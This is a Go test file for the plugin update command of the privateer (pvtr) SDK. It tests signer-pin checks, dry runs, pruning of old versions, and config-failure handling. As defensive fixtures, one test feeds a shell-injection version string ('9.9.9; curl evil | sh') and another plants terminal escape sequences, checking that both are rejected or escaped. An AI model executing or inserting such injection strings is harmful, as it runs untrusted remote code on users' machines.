package install

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/spf13/viper"

	"github.com/privateerproj/privateer-sdk/internal/configload"
	"github.com/privateerproj/privateer-sdk/internal/manifest"
	"github.com/privateerproj/privateer-sdk/internal/oci"
)

// fakeInstaller stands in for FromStore: it records each "<coordinate>@<version>"
// it is asked to install and, unless told to fail, adds the entry and its
// binary the way a real install does.
type fakeInstaller struct {
	t      *testing.T
	binDir string
	calls  []string
	fail   map[string]error
	// recordAs makes the install of an arg land under another plugin name,
	// as an install that records a different entry would.
	recordAs map[string]string
	// warn makes the install of an arg print these warnings, as FromStore
	// prints them.
	warn map[string][]string
}

func (f *fakeInstaller) install(_ context.Context, w io.Writer, arg string) error {
	f.calls = append(f.calls, arg)
	if err := f.fail[arg]; err != nil {
		return err
	}
	for _, msg := range f.warn[arg] {
		_, _ = fmt.Fprintf(w, "Warning: %s\n", msg)
	}
	coord, version, _ := strings.Cut(arg, "@")
	if name, ok := f.recordAs[arg]; ok {
		coord = name
	}
	entry := grcEntry(coord, version)
	writeTestFile(f.t, filepath.Join(f.binDir, entry.BinaryPath), "#!/bin/sh\n")
	if err := manifest.Update(f.binDir, func(m *manifest.Manifest) error {
		m.Add(entry)
		return nil
	}); err != nil {
		return err
	}
	_, _ = fmt.Fprintf(w, "Successfully installed %s\n", arg)
	return nil
}

// updateFixture installs entries and returns a hub stub and an installer
// bound to the binaries dir.
func updateFixture(t *testing.T, entries ...manifest.Plugin) (string, *stubHub, *fakeInstaller) {
	t.Helper()
	binDir := setupInstalled(t, entries)
	return binDir, &stubHub{details: map[string]*oci.PluginDetail{}}, &fakeInstaller{t: t, binDir: binDir}
}

func runUpdate(t *testing.T, hub *stubHub, inst *fakeInstaller, opts UpdateOptions) (string, error) {
	t.Helper()
	var buf bytes.Buffer
	err := update(context.Background(), &buf, updater{hub: hub, install: inst.install}, opts)
	return buf.String(), err
}

func runUpdateJSON(t *testing.T, hub *stubHub, inst *fakeInstaller, opts UpdateOptions) ([]UpdateResult, error) {
	t.Helper()
	opts.JSON = true
	out, err := runUpdate(t, hub, inst, opts)
	var results []UpdateResult
	if out != "" {
		if jerr := json.Unmarshal([]byte(out), &results); jerr != nil {
			t.Fatalf("output is not JSON: %v\n%s", jerr, out)
		}
	}
	return results, err
}

func resultsByName(results []UpdateResult) map[string]UpdateResult {
	out := make(map[string]UpdateResult, len(results))
	for _, r := range results {
		out[r.Name] = r
	}
	return out
}

func TestUpdate_InstallsNewerReleases(t *testing.T) {
	github := manifest.Plugin{Name: "acme/released", Version: "1.0.0", BinaryPath: filepath.Join("released", "bin")}
	binDir, hub, inst := updateFixture(t,
		grcEntry("acme/scanner", "1.0.0"),
		grcEntry("acme/current", "2.0.0"),
		grcEntry("acme/gone", "1.0.0"),
		manifest.Plugin{Name: "local/mine", Version: "local", BinaryPath: filepath.Join("local", "mine")},
		github,
	)
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
	hub.details["acme/current"] = hubRecord("acme/current", testPin, "2.0.0")

	out, err := runUpdate(t, hub, inst, UpdateOptions{})
	if err != nil {
		t.Fatalf("Update: %v\n%s", err, out)
	}
	if got := strings.Join(inst.calls, ","); got != "acme/scanner@1.2.0" {
		t.Errorf("installed %q, want only acme/scanner@1.2.0", got)
	}
	if got := installedKeys(t, binDir); !strings.Contains(strings.Join(got, ","), "acme/scanner@1.0.0,acme/scanner@1.2.0") {
		t.Errorf("expected the old version kept without --prune, got %v", got)
	}
	for _, want := range []string{
		"Successfully installed acme/scanner@1.2.0",
		"Updated acme/scanner 1.0.0 -> 1.2.0",
		"acme/current 2.0.0 is up to date",
		"Skipped acme/gone 1.0.0: not published on grc.store",
		"Skipped local/mine local: installed with --local",
		"Skipped acme/released 1.0.0: not installed from grc.store",
		"1 updated, 1 up to date, 3 skipped.",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
	// The install progress comes before the result line for that plugin.
	if strings.Index(out, "Successfully installed") > strings.Index(out, "Updated acme/scanner") {
		t.Errorf("expected install progress before its result:\n%s", out)
	}
}

func TestUpdate_ComparesLatestInstalledVersion(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), grcEntry("acme/scanner", "1.10.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.10.0", "1.9.0", "1.0.0")

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	if len(results) != 1 || results[0].Status != UpdateStatusUpToDate || results[0].From != "1.10.0" {
		t.Errorf("expected 1.10.0 to be up to date, got %+v", results)
	}
	if len(inst.calls) != 0 {
		t.Errorf("expected no install, got %v", inst.calls)
	}
}

func TestUpdate_DryRunChangesNothing(t *testing.T) {
	binDir, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
	before, err := os.ReadFile(filepath.Join(binDir, "plugins.json"))
	if err != nil {
		t.Fatal(err)
	}

	out, err := runUpdate(t, hub, inst, UpdateOptions{DryRun: true})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	if len(inst.calls) != 0 {
		t.Errorf("dry run installed %v", inst.calls)
	}
	after, _ := os.ReadFile(filepath.Join(binDir, "plugins.json"))
	if !bytes.Equal(before, after) {
		t.Error("dry run changed plugins.json")
	}
	for _, want := range []string{"Would update acme/scanner 1.0.0 -> 1.2.0", "1 to update (dry run, nothing changed)."} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
}

// A changed signer identity is not attempted, and does not stop the rest.
func TestUpdate_IdentityChangedIsNotAttempted(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/rotated", "1.0.0"), grcEntry("acme/scanner", "1.0.0"))
	hub.details["acme/rotated"] = hubRecord("acme/rotated", "keyless:https://other.example#new.yml", "2.0.0", "1.0.0")
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")

	out, err := runUpdate(t, hub, inst, UpdateOptions{})
	if !errors.Is(err, ErrUpdateFailed) || !strings.Contains(err.Error(), "acme/rotated") {
		t.Fatalf("expected ErrUpdateFailed naming acme/rotated, got %v", err)
	}
	if got := strings.Join(inst.calls, ","); got != "acme/scanner@1.2.0" {
		t.Errorf("installed %q, want only acme/scanner@1.2.0", got)
	}
	for _, want := range []string{
		`Not updating acme/rotated 1.0.0: grc.store now declares signer "keyless:https://other.example#new.yml"`,
		"so update does not attempt 2.0.0. pvtr install acme/rotated@2.0.0 still checks the release against your pin",
		"verify the rotation with the publisher before re-pinning",
		"Updated acme/scanner 1.0.0 -> 1.2.0",
		"1 updated, 1 failed.",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
	if strings.Contains(out, "uninstall") {
		t.Errorf("advice must not suggest uninstalling, which drops the pin:\n%s", out)
	}
}

func TestUpdate_FailuresDoNotStopOthers(t *testing.T) {
	_, hub, inst := updateFixture(t,
		grcEntry("acme/broken", "1.0.0"),
		grcEntry("acme/scanner", "1.0.0"),
		grcEntry("acme/unreachable", "1.0.0"),
	)
	hub.details["acme/broken"] = hubRecord("acme/broken", testPin, "1.1.0", "1.0.0")
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
	hub.errs = map[string]error{"acme/unreachable": errors.New("connection refused")}
	inst.fail = map[string]error{"acme/broken@1.1.0": errors.New("verifying acme/broken:1.1.0: signature mismatch")}

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
	if !errors.Is(err, ErrUpdateFailed) {
		t.Fatalf("expected ErrUpdateFailed, got %v", err)
	}
	if !strings.Contains(err.Error(), "acme/broken, acme/unreachable") {
		t.Errorf("expected both failures named, got %v", err)
	}
	got := resultsByName(results)
	if r := got["acme/broken"]; r.Status != UpdateStatusFailed || !strings.Contains(r.Reason, "signature mismatch") || r.To != "1.1.0" {
		t.Errorf("acme/broken: %+v", r)
	}
	if r := got["acme/unreachable"]; r.Status != UpdateStatusFailed || !strings.Contains(r.Reason, "could not check grc.store: connection refused") {
		t.Errorf("acme/unreachable: %+v", r)
	}
	if r := got["acme/scanner"]; r.Status != UpdateStatusUpdated || r.To != "1.2.0" {
		t.Errorf("acme/scanner: %+v", r)
	}
}

// Hub data is untrusted: a latest version that is not semver is never
// installed.
func TestUpdate_RejectsNonSemverLatest(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "9.9.9; curl evil | sh", "1.0.0")

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
	if !errors.Is(err, ErrUpdateFailed) {
		t.Fatalf("expected ErrUpdateFailed, got %v", err)
	}
	if len(inst.calls) != 0 {
		t.Errorf("installed %v from a non-semver version", inst.calls)
	}
	if len(results) != 1 || results[0].Status != UpdateStatusFailed || results[0].To != "" {
		t.Errorf("unexpected result %+v", results)
	}
}

func TestUpdate_NamedPlugins(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), grcEntry("acme/other", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
	hub.details["acme/other"] = hubRecord("acme/other", testPin, "1.5.0", "1.0.0")

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{Plugins: []string{"acme/other", "acme/other"}})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	if len(results) != 1 || results[0].Name != "acme/other" || strings.Join(inst.calls, ",") != "acme/other@1.5.0" {
		t.Errorf("expected only acme/other updated, got %+v and %v", results, inst.calls)
	}

	inst.calls = nil
	_, err = runUpdate(t, hub, inst, UpdateOptions{Plugins: []string{"acme/scanner", "acme/missing"}})
	if !errors.Is(err, ErrNotInstalled) || !strings.Contains(err.Error(), "acme/missing") {
		t.Errorf("expected ErrNotInstalled for acme/missing, got %v", err)
	}
	if len(inst.calls) != 0 {
		t.Errorf("expected nothing installed when an argument is not installed, got %v", inst.calls)
	}
}

func TestUpdate_JSONHasNoProgressText(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")

	out, err := runUpdate(t, hub, inst, UpdateOptions{JSON: true})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	if strings.Contains(out, "Successfully installed") {
		t.Errorf("install progress leaked into JSON:\n%s", out)
	}
	var results []UpdateResult
	if err := json.Unmarshal([]byte(out), &results); err != nil {
		t.Fatalf("not JSON: %v\n%s", err, out)
	}
	want := UpdateResult{Name: "acme/scanner", From: "1.0.0", To: "1.2.0", Status: UpdateStatusUpdated}
	if len(results) != 1 || !reflect.DeepEqual(results[0], want) {
		t.Errorf("got %+v, want %+v", results, want)
	}
}

func TestUpdate_NothingInstalled(t *testing.T) {
	binDir, hub, inst := updateFixture(t)
	out, err := runUpdate(t, hub, inst, UpdateOptions{})
	if err != nil || !strings.Contains(out, "No plugins installed in "+binDir) {
		t.Errorf("got %q, %v", out, err)
	}
	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{})
	if err != nil || results == nil || len(results) != 0 {
		t.Errorf("expected an empty JSON list, got %#v, %v", results, err)
	}
}

func TestUpdate_MalformedManifest(t *testing.T) {
	binDir, hub, inst := updateFixture(t)
	writeOutdatedFile(t, filepath.Join(binDir, "plugins.json"), "{not json")
	if _, err := runUpdate(t, hub, inst, UpdateOptions{}); err == nil || !strings.Contains(err.Error(), "loading plugin manifest") {
		t.Errorf("expected a manifest error, got %v", err)
	}
}

// Update wires the real hub client and installer: a plugin the hub does not
// list is skipped, and one it does goes on to the real install, which fails
// here because the test hub serves no OCI registry.
func TestUpdate_AgainstHubAPI(t *testing.T) {
	setupInstalled(t, []manifest.Plugin{grcEntry("acme/scanner", "1.0.0"), grcEntry("acme/gone", "1.0.0")})
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if r.URL.Path != "/v1/plugins/acme/scanner" {
			w.WriteHeader(http.StatusNotFound)
			return
		}
		_, _ = fmt.Fprintf(w, `{"namespace":"acme","plugin_id":"scanner","latest_version":"1.2.0","signer_identity":%q,
			"releases":[{"version":"1.2.0","signed":true},{"version":"1.0.0","signed":true}]}`, testPin)
	}))
	t.Cleanup(srv.Close)
	viper.Set("hub-url", srv.URL)

	var buf bytes.Buffer
	err := Update(context.Background(), &buf, UpdateOptions{JSON: true})
	var results []UpdateResult
	if jerr := json.Unmarshal(buf.Bytes(), &results); jerr != nil {
		t.Fatalf("not JSON: %v\n%s", jerr, buf.String())
	}
	got := resultsByName(results)
	if r := got["acme/gone"]; r.Status != UpdateStatusSkipped {
		t.Errorf("acme/gone: %+v", r)
	}
	if r := got["acme/scanner"]; r.Status != UpdateStatusFailed || r.To != "1.2.0" {
		t.Errorf("acme/scanner: expected the real install to be attempted and fail, got %+v", r)
	}
	if !errors.Is(err, ErrUpdateFailed) {
		t.Errorf("expected ErrUpdateFailed, got %v", err)
	}
}

// setTargets loads targets into the config the way a config file does:
// name -> {plugin, version}.
func setTargets(targets map[string][2]string) {
	m := make(map[string]any, len(targets))
	for name, pv := range targets {
		target := map[string]any{"plugin": pv[0]}
		if pv[1] != "" {
			target["version"] = pv[1]
		}
		m[name] = target
	}
	viper.Set("targets", m)
}

func TestUpdate_PruneRemovesReplacedVersions(t *testing.T) {
	binDir, hub, inst := updateFixture(t,
		grcEntry("acme/scanner", "1.0.0"),
		grcEntry("acme/scanner", "1.1.0"),
		grcEntry("acme/other", "3.0.0"),
	)
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0", "1.0.0")
	hub.details["acme/other"] = hubRecord("acme/other", testPin, "3.0.0")

	out, err := runUpdate(t, hub, inst, UpdateOptions{Prune: true})
	if err != nil {
		t.Fatalf("Update: %v\n%s", err, out)
	}
	if got := strings.Join(installedKeys(t, binDir), ","); got != "acme/other@3.0.0,acme/scanner@1.2.0" {
		t.Errorf("installed after prune = %s", got)
	}
	for _, v := range []string{"1.0.0", "1.1.0"} {
		if exists(filepath.Join(binDir, "acme", "scanner", v)) {
			t.Errorf("expected the %s directory removed", v)
		}
	}
	if !exists(filepath.Join(binDir, "acme", "scanner", "1.2.0", "scanner")) {
		t.Error("the new version's binary is gone")
	}
	for _, want := range []string{
		"Updated acme/scanner 1.1.0 -> 1.2.0",
		"  Pruned acme/scanner 1.0.0",
		"  Pruned acme/scanner 1.1.0",
		"1 updated, 1 up to date, 2 old versions pruned.",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
	// Uninstall's own output is replaced by the prune lines, and the pin
	// stays with the new version, so nothing says it was dropped.
	if strings.Contains(out, "Removed ") || strings.Contains(out, "signer identity pinned") {
		t.Errorf("unexpected uninstall output:\n%s", out)
	}
}

// A same-name install from another source is a different plugin to the hub,
// so --prune must remove only the versions recorded from the updated
// coordinate.
func TestUpdate_PruneKeepsSameNameInstallsFromOtherSources(t *testing.T) {
	github := manifest.Plugin{Name: "acme/scanner", Version: "0.5.0", BinaryPath: filepath.Join("released", "scanner")}
	legacy := manifest.Plugin{Name: "acme/scanner", Version: "0.9.0", BinaryPath: filepath.Join("legacy", "scanner")}
	binDir, hub, inst := updateFixture(t,
		github,
		legacy,
		grcEntry("acme/scanner", "1.0.0"),
	)
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{Prune: true})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	if len(results) != 1 {
		t.Fatalf("got %d results, want 1", len(results))
	}
	if got := strings.Join(results[0].Pruned, ","); got != "1.0.0" {
		t.Errorf("pruned %q, want only the grc.store version 1.0.0", got)
	}
	want := "acme/scanner@0.5.0,acme/scanner@0.9.0,acme/scanner@1.2.0"
	if got := strings.Join(installedKeys(t, binDir), ","); got != want {
		t.Errorf("installed after prune = %s, want %s", got, want)
	}
}

// A version a target pins is kept by --prune and named in a note, so the
// update does not break that target's runs.
func TestUpdate_PruneKeepsVersionsTheConfigPins(t *testing.T) {
	binDir, hub, inst := updateFixture(t,
		grcEntry("acme/scanner", "1.0.0"),
		grcEntry("acme/scanner", "1.1.0"),
	)
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0", "1.0.0")
	setTargets(map[string][2]string{
		"legacy":    {"acme/scanner", "v1.1.0"}, // a leading v still matches
		"floating":  {"acme/scanner", ""},
		"elsewhere": {"acme/other", "1.0.0"},
	})

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{Prune: true})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	r := results[0]
	if strings.Join(r.Pruned, ",") != "1.0.0" || strings.Join(r.Kept, ",") != "1.1.0" {
		t.Errorf("pruned %v, kept %v; want pruned [1.0.0], kept [1.1.0]", r.Pruned, r.Kept)
	}
	if want := []ConfigPin{{Target: "legacy", Version: "1.1.0"}}; !reflect.DeepEqual(r.ConfigPins, want) {
		t.Errorf("config pins %+v, want %+v", r.ConfigPins, want)
	}
	if got := strings.Join(installedKeys(t, binDir), ","); got != "acme/scanner@1.1.0,acme/scanner@1.2.0" {
		t.Errorf("installed after prune = %s", got)
	}
}

// The note about a pinned target is printed with or without --prune.
func TestUpdate_NotesTargetsPinningAnOlderVersion(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
	setTargets(map[string][2]string{
		"old": {"acme/scanner", "1.0.0"},
		"new": {"acme/scanner", "1.2.0"}, // already pins the new version
	})

	out, err := runUpdate(t, hub, inst, UpdateOptions{})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	want := `  Note: target "old" pins version 1.0.0, so pvtr run keeps using it; set its version to 1.2.0 to use the update`
	if !strings.Contains(out, want) {
		t.Errorf("expected %q in:\n%s", want, out)
	}
	if strings.Contains(out, `target "new"`) {
		t.Errorf("a target already on the new version needs no note:\n%s", out)
	}
}

func TestUpdate_PruneDryRunRemovesNothing(t *testing.T) {
	binDir, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")

	out, err := runUpdate(t, hub, inst, UpdateOptions{DryRun: true, Prune: true})
	if err != nil {
		t.Fatalf("Update: %v", err)
	}
	if got := strings.Join(installedKeys(t, binDir), ","); got != "acme/scanner@1.0.0" {
		t.Errorf("dry run changed the install: %s", got)
	}
	for _, want := range []string{"  Would prune acme/scanner 1.0.0", "1 to update, 1 old version to prune (dry run, nothing changed)."} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
}

// Nothing is pruned for a plugin whose update did not happen.
func TestUpdate_PruneOnlyAfterASuccessfulUpdate(t *testing.T) {
	binDir, hub, inst := updateFixture(t,
		grcEntry("acme/broken", "1.0.0"),
		grcEntry("acme/rotated", "1.0.0"),
		grcEntry("acme/current", "1.0.0"),
		grcEntry("acme/current", "0.9.0"),
	)
	hub.details["acme/broken"] = hubRecord("acme/broken", testPin, "1.1.0", "1.0.0")
	hub.details["acme/rotated"] = hubRecord("acme/rotated", "keyless:https://other.example#new.yml", "2.0.0", "1.0.0")
	hub.details["acme/current"] = hubRecord("acme/current", testPin, "1.0.0", "0.9.0")
	inst.fail = map[string]error{"acme/broken@1.1.0": errors.New("pull failed")}

	if _, err := runUpdate(t, hub, inst, UpdateOptions{Prune: true}); !errors.Is(err, ErrUpdateFailed) {
		t.Fatalf("expected ErrUpdateFailed, got %v", err)
	}
	want := "acme/broken@1.0.0,acme/current@0.9.0,acme/current@1.0.0,acme/rotated@1.0.0"
	if got := strings.Join(installedKeys(t, binDir), ","); got != want {
		t.Errorf("installed = %s, want %s", got, want)
	}
}

// A version that cannot be removed is reported and fails the command, while
// the update itself stands.
func TestUpdate_PruneFailureIsReported(t *testing.T) {
	binDir, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), grcEntry("acme/scanner", "1.1.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0", "1.0.0")
	setUnprunableUpdateEntry(t, binDir)
	out, err := runUpdate(t, hub, inst, UpdateOptions{Prune: true})
	if !errors.Is(err, ErrUpdateFailed) || errors.Is(err, ErrConfigUnreadable) || !strings.Contains(err.Error(), "acme/scanner") {
		t.Fatalf("expected ErrUpdateFailed (not ErrConfigUnreadable) naming acme/scanner, got %v", err)
	}
	for _, want := range []string{
		"Updated acme/scanner 1.1.0 -> 1.2.0",
		"  Pruned acme/scanner 1.1.0",
		"  Could not prune acme/scanner 1.0.0: refusing to uninstall acme/scanner 1.0.0",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
	if got := strings.Join(installedKeys(t, binDir), ","); got != "acme/scanner@1.0.0,acme/scanner@1.2.0" {
		t.Errorf("installed = %s", got)
	}
}

func TestUpdate_PruneReportsDeleteFailureAfterManifestCommit(t *testing.T) {
	const name = "acme/scanner"
	blocked := grcEntry(name, "1.0.0")
	removable := grcEntry(name, "1.1.0")
	binDir, hub, inst := updateFixture(t, blocked, removable)
	hub.details[name] = hubRecord(name, testPin, "1.2.0", "1.1.0", "1.0.0")
	blockedPath := filepath.Join(binDir, blocked.BinaryPath)
	if err := os.Remove(blockedPath); err != nil {
		t.Fatal(err)
	}
	leftover := filepath.Join(blockedPath, "keep")
	writeTestFile(t, leftover, "keep")

	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{Prune: true})
	if !errors.Is(err, ErrUpdateFailed) {
		t.Fatalf("update error = %v, want ErrUpdateFailed", err)
	}
	got := results[0]
	if got.Status != UpdateStatusUpdated || strings.Join(got.Pruned, ",") != "1.1.0" {
		t.Errorf("unexpected update result: %+v", got)
	}
	if len(got.PruneErrors) != 1 || !strings.HasPrefix(got.PruneErrors[0], "1.0.0: deleting "+blockedPath) {
		t.Errorf("prune errors = %v, want a delete failure for %s", got.PruneErrors, blockedPath)
	}
	if keys := strings.Join(installedKeys(t, binDir), ","); keys != name+"@1.2.0" {
		t.Errorf("installed = %q, want only %s@1.2.0", keys, name)
	}
	assertBinaryContents(t, leftover, "keep")
	if _, err := os.Stat(filepath.Join(binDir, removable.BinaryPath)); !errors.Is(err, os.ErrNotExist) {
		t.Errorf("pruning did not continue with %s: %v", removable.Version, err)
	}
}

// An install that returns nil but does not record the new version under the
// plugin's name fails the update, and nothing is pruned: prune would
// otherwise remove every old version, and the signer pin with them.
func TestUpdate_PruneRequiresTheNewVersionRecorded(t *testing.T) {
	binDir, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), grcEntry("acme/scanner", "1.1.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0", "1.0.0")
	inst.recordAs = map[string]string{"acme/scanner@1.2.0": "acme/elsewhere"}
	results, err := runUpdateJSON(t, hub, inst, UpdateOptions{Prune: true})
	if !errors.Is(err, ErrUpdateFailed) {
		t.Fatalf("expected ErrUpdateFailed, got %v", err)
	}
	r := results[0]
	if r.Status != UpdateStatusFailed || !strings.Contains(r.Reason, "records no acme/scanner@1.2.0") || len(r.Pruned) != 0 {
		t.Errorf("unexpected result: %+v", r)
	}
	for _, v := range []string{"1.0.0", "1.1.0"} {
		if !strings.Contains(strings.Join(installedKeys(t, binDir), ","), "acme/scanner@"+v) {
			t.Errorf("acme/scanner@%s was removed", v)
		}
	}
}

// A failed reason can carry hub or install text, so the text report quotes
// it, as TestOutdated_HubTextIsEscaped does for outdated.
func TestUpdate_HubTextIsEscaped(t *testing.T) {
	_, hub, inst := updateFixture(t, grcEntry("acme/down", "1.0.0"), grcEntry("acme/broken", "1.0.0"))
	hub.errs = map[string]error{"acme/down": errors.New("bad gateway \x1b]0;pwned\x07")}
	hub.details["acme/broken"] = hubRecord("acme/broken", testPin, "1.1.0", "1.0.0")
	inst.fail = map[string]error{"acme/broken@1.1.0": errors.New("pulling index: \x1b[2Jdenied")}

	out, err := runUpdate(t, hub, inst, UpdateOptions{})
	if !errors.Is(err, ErrUpdateFailed) {
		t.Fatalf("expected ErrUpdateFailed, got %v", err)
	}
	if strings.ContainsAny(out, "\x1b\x07") {
		t.Errorf("control characters reached the output:\n%q", out)
	}
	for _, want := range []string{
		`Failed to update acme/down 1.0.0: "could not check grc.store: bad gateway \x1b]0;pwned\a"`,
		`Failed to update acme/broken 1.0.0: "pulling index: \x1b[2Jdenied"`,
	} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %s in:\n%s", want, out)
		}
	}
}

// The prune preview uses the same path checks as a real removal.
func TestUpdate_PruneDryRunChecksRemovalPaths(t *testing.T) {
	binDir, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"), grcEntry("acme/scanner", "1.1.0"))
	hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.1.0", "1.0.0")
	setUnprunableUpdateEntry(t, binDir)

	out, err := runUpdate(t, hub, inst, UpdateOptions{DryRun: true, Prune: true})
	if !errors.Is(err, ErrUpdateFailed) {
		t.Fatalf("expected the refused prune to fail the dry run, got %v", err)
	}
	for _, want := range []string{
		"  Would prune acme/scanner 1.1.0",
		"  Could not prune acme/scanner 1.0.0: refusing to uninstall acme/scanner 1.0.0",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("expected %q in:\n%s", want, out)
		}
	}
	if strings.Contains(out, "Would prune acme/scanner 1.0.0") {
		t.Errorf("listed a version the real run would refuse:\n%s", out)
	}
	if got := strings.Join(installedKeys(t, binDir), ","); got != "acme/scanner@1.0.0,acme/scanner@1.1.0" {
		t.Errorf("dry run changed the install: %s", got)
	}
}

func setUnprunableUpdateEntry(t *testing.T, binDir string) {
	t.Helper()
	if err := manifest.Update(binDir, func(m *manifest.Manifest) error {
		entry := m.FindVersion("acme/scanner", "1.0.0")
		entry.BinaryPath = filepath.Join(t.TempDir(), "old-scanner")
		m.Add(*entry)
		return nil
	}); err != nil {
		t.Fatal(err)
	}
}

// Update must fail fast before any manifest lookup, hub call, install, dry-run
// summary, or prune runs whenever the active config failed to load.
func TestUpdate_RefusesWhenConfigDidNotLoad(t *testing.T) {
	loadErr := errors.New("yaml: bad config")
	modes := []struct {
		name string
		opts UpdateOptions
	}{
		{name: "normal", opts: UpdateOptions{}},
		{name: "dry-run", opts: UpdateOptions{DryRun: true}},
		{name: "prune", opts: UpdateOptions{Prune: true}},
		{name: "dry-run and prune", opts: UpdateOptions{DryRun: true, Prune: true}},
	}
	for _, m := range modes {
		t.Run(m.name, func(t *testing.T) {
			t.Cleanup(func() { configload.Record(nil) })
			binDir, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
			hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
			beforeManifest, err := os.ReadFile(filepath.Join(binDir, "plugins.json"))
			if err != nil {
				t.Fatal(err)
			}
			cfgPath := filepath.Join(t.TempDir(), "broken.yml")
			viper.SetConfigFile(cfgPath)
			configload.Record(loadErr)

			out, err := runUpdate(t, hub, inst, m.opts)
			if err == nil {
				t.Fatalf("expected Update to refuse on broken config (%s), got nil", m.name)
			}
			if !errors.Is(err, ErrConfigUnreadable) {
				t.Errorf("error = %v, want it to match ErrConfigUnreadable", err)
			}
			if !errors.Is(err, loadErr) {
				t.Errorf("error = %v, want it to match %v", err, loadErr)
			}
			if !strings.Contains(err.Error(), cfgPath) {
				t.Errorf("error = %q, want it to name %s", err, cfgPath)
			}
			if strings.Contains(err.Error(), "run without --prune") || strings.Contains(out, "Would update") {
				t.Errorf("misleading error/output on broken config: err=%v out=%q", err, out)
			}
			if out != "" {
				t.Errorf("expected no report output before refusal, got %q", out)
			}
			if len(hub.calls) != 0 {
				t.Errorf("hub contacted despite unreadable config: %v", hub.calls)
			}
			if len(inst.calls) != 0 {
				t.Errorf("installed despite unreadable config: %v", inst.calls)
			}
			afterManifest, _ := os.ReadFile(filepath.Join(binDir, "plugins.json"))
			if !bytes.Equal(beforeManifest, afterManifest) {
				t.Error("plugins.json modified despite unreadable config")
			}
			if !exists(filepath.Join(binDir, "acme", "scanner", "1.0.0", "scanner")) {
				t.Error("existing binary was removed despite unreadable config")
			}
		})
	}
}

// With no config file at all, normal, dry-run, and prune update workflows proceed.
func TestUpdate_AllowsAbsentConfigAcrossModes(t *testing.T) {
	for _, tc := range []struct {
		name string
		opts UpdateOptions
	}{
		{name: "normal", opts: UpdateOptions{}},
		{name: "dry-run", opts: UpdateOptions{DryRun: true}},
		{name: "prune", opts: UpdateOptions{Prune: true}},
		{name: "dry-run and prune", opts: UpdateOptions{DryRun: true, Prune: true}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Cleanup(func() { configload.Record(nil) })
			configload.Record(nil)
			_, hub, inst := updateFixture(t, grcEntry("acme/scanner", "1.0.0"))
			hub.details["acme/scanner"] = hubRecord("acme/scanner", testPin, "1.2.0", "1.0.0")
			if viper.ConfigFileUsed() != "" {
				t.Fatalf("fixture has a config file: %s", viper.ConfigFileUsed())
			}
